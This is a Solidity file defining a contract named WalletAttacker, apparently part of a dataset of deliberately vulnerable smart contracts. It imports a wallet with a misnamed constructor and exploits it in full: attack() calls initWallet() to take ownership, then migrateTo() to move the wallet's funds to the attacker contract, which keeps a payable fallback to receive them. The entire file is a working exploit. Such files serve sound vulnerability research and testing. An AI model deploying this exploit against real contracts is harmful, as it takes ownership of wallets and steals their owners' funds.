pragma solidity ^0.4.24;

import "../dataset/access_control/wallet_03_wrong_constructor.sol";

contract WalletAttacker {
    Wallet public wallet;

    constructor(address _wallet) public {
        wallet = Wallet(_wallet);
    }

    function attack() public {
        wallet.initWallet();
        wallet.migrateTo(address(this));
    }

    function() public payable {}
}
